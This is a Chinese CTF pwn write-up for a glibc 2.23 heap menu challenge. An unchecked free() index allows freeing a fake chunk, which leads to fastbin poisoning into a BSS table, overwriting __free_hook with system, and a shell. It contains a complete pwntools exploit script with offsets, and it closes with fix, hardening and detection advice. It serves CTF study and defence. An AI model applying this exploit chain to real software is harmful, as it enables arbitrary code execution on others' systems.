---
id: ctf-pwn-free-index-unchecked-fake-chunk-fastbin-bss-freehook-system
title: free() 索引未校验：按全局表基址 + index*0x10 算出指针 free 堆上伪造 chunk，fastbin 投毒把 malloc 引到 BSS 表区改表项指向 __free_hook，edit 写 system 后 free('/bin/sh')
type: scenario
domain: ctf
path: ctf/pwn
technique: unchecked-free-index-fake-chunk-fastbin-bss-table-freehook
tags:
- ctf
- pwn
- heap
- free
- index-oob
- fastbin
- bss
- free-hook
- system
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1330
  verified_at: '2026-12-16T20:02:12+08:00'
  notes: 已对照原文堆菜单题脚本核对：free 未校验 index、index=(heap+0x10-0x602060)/0x10、leak() 的 5×0x100 与交错 free(3)(1)(4)(2)(0)+add(0x100/0x210/0x100)+show、libc_base=-0x3c4b78/heap=-0x110、add(0x60,p64(0)+p64(heap+0x10))、edit(0,p64(0x602078))、add(0x60,p64(__free_hook))、edit(2,system)、free(1) 均一致。无 sources/source_url，domain 与 path 首段一致，未含赛事/题目名；无版本声明。
url: /docs/ctf/pwn/ctf-pwn-free-index-unchecked-fake-chunk-fastbin-bss-freehook-system/
draft: false
kb_aliases:
- free index 未校验
- 越界 index free
- 任意地址 free 伪造 chunk
- fake chunk fastbin 投毒
- BSS 指针表 fastbin
- free_hook system
- index 越界释放堆块
---

## 一句话结论

堆菜单题在 `free(idx)` 时只检查/不检查 index 是否合法，程序把 index 当偏移换算成全局指针表（原文 0x602060 起、步长 0x10）里的地址直接 `free`，于是可以令 `index=(heap+0x10-0x602060)/0x10` 去释放堆上的伪造 chunk；先用普通 0x100 块在 unsorted bin 泄 libc/heap，再借伪造的 0x60 块做 fastbin 投毒，让下一次 malloc 返回 BSS 的全局表附近（0x602078），把表项（2 号）指针改成 `__free_hook`，随后 `edit(2, system)` 写入 system，`free(1)`（内容 `/bin/sh`）触发 `system('/bin/sh')`。

## 原理

- **free 的 index 未校验 → 任意相对地址 free**：程序维护全局表（原文地址 0x602060，每项 0x10 字节，推测为 {ptr, size} 或 {ptr, ...}）。`free(idx)` 直接用 `ptr = BASE + idx*0x10`（再可能取内容）作参数调用 `free()`，未检查 idx 范围。取 `idx = (heap+0x10-0x602060)/0x10`，`ptr` 就落到堆上的 `heap+0x10`；之前已通过 `add(0x60, p64(0)+p64(heap+0x10))` 在该处布置了可过 free 检查的伪造 chunk 头/链表指针，于是 `free(fake)` 把一个非法 chunk 送进分配器（原文 libc 2.23，无 tcache，走 fastbin）。
- **先泄露 libc 与 heap（unsorted bin）**：原文 `leak()` 先 `add(0x100)` 五个块，交错 `free(3),free(1),free(4),free(2),free(0)` 再 `add(0x100,'0'*8)`、`add(0x210,'1'*8)`、`add(0x100,'2'*8)`、`show()`，从 unsorted bin 的 fd/bk 读出 libc 地址与堆地址；`libc_base = leak - 0x3c4b78`（libc 2.23 main_arena+88），`heap = leak2 - 0x110`。
- **fastbin 投毒到 BSS 表区**：释放伪造 0x60 chunk 后，`edit(0, p64(0x602078))` 把 fastbin 链的 fd 指到 0x602078（BSS 表项/表区）；连续 `add(0x60, ...)` 时，一次弹出原 fastbin chunk，下一次 malloc 返回 0x602078。`add(0x60, p64(libc.sym['__free_hook']))` 把 `__free_hook` 地址写进 0x602078 处的表项（使 2 号表项的指针变成 `__free_hook`），再 `edit(2, p64(system))` 即向 `__free_hook` 写 system。
- **触发**：在 1 号 chunk 内容放 `/bin/sh\x00`（前面 `add(0x60, '/bin/sh\x00')`），最后 `free(1)` 时 glibc 调用 `__free_hook(chunk)` → `system("/bin/sh")` 拿 shell。
- **为什么可行**：glibc 2.23 的 fastbin 只检查 size 与双链表环，不校验 free 的地址是否来自合法 malloc；free 索引越界让攻击者能“凭表基址算任意指针”去 free 伪造堆块；再借 fastbin 分配可返回任意地址；BSS 表区 0x602078 落在可分配到的非法 chunk 位置，从而把指针表改为指向 hook 实现任意写。

## 触发条件

- 堆菜单（add/edit/show/free）程序，`free(idx)` 的 idx 没有范围/in-use 检查，且指针由全局表基址 + idx*固定步长换算而来（原文 0x602060、0x10 步长）。
- 可先通过 unsorted bin 等得到 libc 与堆地址（原文 libc 2.23，`libc_base = leak - 0x3c4b78`、`heap = leak - 0x110`）。
- libc 有 `__free_hook`（<2.34 常见）；目标可写 BSS 表区/可分配 0x60 fastbin 块；存在可写入 0x60 大小（chunk 0x70）的 size 字段伪造条件。
- 程序能 edit 某号 chunk 内容（用于改 fastbin fd 和写 system）。

## 利用步骤

1. 分析 `free(idx)` 的换算：确认是 `free(BASE + idx*0x10)` 还是取 `BASE+idx*0x10` 处的指针；在 gdb 本地算出 `heap` 后构造 `idx=(heap+0x10-0x602060)/0x10`。
2. 泄露：按原文先 `add(0x100)` 五块并交错 `free(3),free(1),free(4),free(2),free(0)`，再 `add(0x100,'0'*8)`、`add(0x210,'1'*8)`、`add(0x100,'2'*8)` 后 `show()` 读出 libc、heap（`libc_base = leak - 0x3c4b78`，`heap = leak2 - 0x110`）。
3. 布置伪造 chunk：`add(0x60, p64(0)+p64(heap+0x10))`、`add(0x60, '/bin/sh\x00')`（1 号）、`add(0x7f, '2')` 等，确保 heap+0x10 处有合法的 prev_size/size。
4. 越界 free：`free((heap+0x10-0x602060)/0x10)` 把伪造 0x60 chunk 释放进 fastbin。
5. 投毒：`edit(0, p64(0x602078))` 改 fastbin fd；`add(0x60, '3')` 弹出原块，`add(0x60, p64(libc.sym['__free_hook']))` 让 malloc 落到 0x602078 并改写表项（指向 __free_hook）。
6. 写 system 并触发：`edit(2, p64(libc.sym['system']))` 覆盖 `__free_hook`；`free(1)`（1 号 chunk 为 `/bin/sh\x00`）→ `system('/bin/sh')`。

## PoC

原文 exp 主体（地址/偏移按本地 libc 与二进制核对）：

```python
from pwn import *

def leak():
    add(0x100, b'0'); add(0x100, b'1'); add(0x100, b'2')
    add(0x100, b'3'); add(0x100, b'4')
    free(3); free(1); free(4); free(2); free(0)
    add(0x100, b'0'*8); add(0x210, b'1'*8); add(0x100, b'2'*8)
    show()
    p.recvuntil(b'1'*8)
    libc_base = u64(p.recvuntil(b'2 : ' + b'2'*8, drop=True).ljust(8, b'\x00')) - 0x3c4b78
    heap = u64(p.recvuntil(b'=', drop=True).ljust(8, b'\x00')) - 0x110
    free(0); free(1); free(2)
    return heap, libc_base

heap, libc_base = leak()
libc.address = libc_base

add(0x60, p64(0) + p64(heap + 0x10))      # 布置伪造 chunk
add(0x60, b'/bin/sh\x00')                 # 1 号
add(0x7f, b'2')

free((heap + 0x10 - 0x602060) // 0x10)    # 越界 index → free(heap+0x10) 假 chunk
edit(0, p64(0x602078))                    # fastbin fd 投毒到 BSS 表区
add(0x60, b'3')
add(0x60, p64(libc.sym['__free_hook']))   # 改 0x602078 处表项指向 __free_hook
edit(2, p64(libc.sym['system']))          # __free_hook = system
free(1)                                   # system('/bin/sh')
```

（原文 leak 中 recvuntil 的分隔符按交互略写；`(heap+0x10-0x602060)//0x10` 为整数换算，需保证整除/对齐，地址按本地 gdb 确认。）

## 变体与关联

- 没有 unsorted bin 泄露时：先利用越界 free 得到 overlapping / fastbin dup，从 fastbin fd 读 heap 或从 GOT/全局变量读 libc；glibc ≥2.27 有 tcache 时，越界 free 的伪造 chunk 可直接进 tcache，改 `tcache->fd` 投毒（注意 tcache key/safe-linking）。
- `__free_hook` 在 glibc 2.34+ 移除，可改 `__malloc_hook`（≤2.33）/FSOP/exit_funcs。
- 表项结构可能是 {ptr, size} 或 {ptr, ...}；有的题里 free(idx) 取的是表项里的指针，此时越界 free 的并非 `BASE+idx*0x10`，需重新分析。
- 关联：[[ctf-pwn-glibc227-tcache-dup-stdout-leak-freehook-system]]、[[binary-pwn-heap-arbitrary-free-unsorted-carve-pointer-array-arb-rw]]、[[binary-pwn-heap-fastbin-dup-bss-chunk-arbitrary-alloc]]、[[ctf-pwn-menu-uaf-heap-overflow-tcache-poison-freehook-system]]。
- 边界：free 时 glibc 会校验 chunk size 是否合法/是否对齐，伪造 chunk 头要满足；BSS 目标地址需可被 malloc 接受（对齐、size 字段可写）；RELRO 不影响堆/BSS 写。

## 检测与防御

- 修复：free/删除接口校验 idx ∈ [0, N) 且该项处于 in-use 状态；不要用用户输入算指针地址；全局表项用结构体+边界检查（数组下标）。
- 加固：升级 glibc（2.29+ tcache key/safe-linking，2.34+ 移除 malloc/free hooks）；开启 PIE/Canary/Full RELRO；减少可写的全局函数指针表。
- 检测：请求中出现超大/负数/非整数 index；同一连接内出现异常 `free` 地址落在堆内部非 chunk 起始、紧邻 BSS 的分配；堆操作日志中新增/释放/编辑序列异常（先大量 0x100/0x210 交错 leave 再 0x60 分配）。
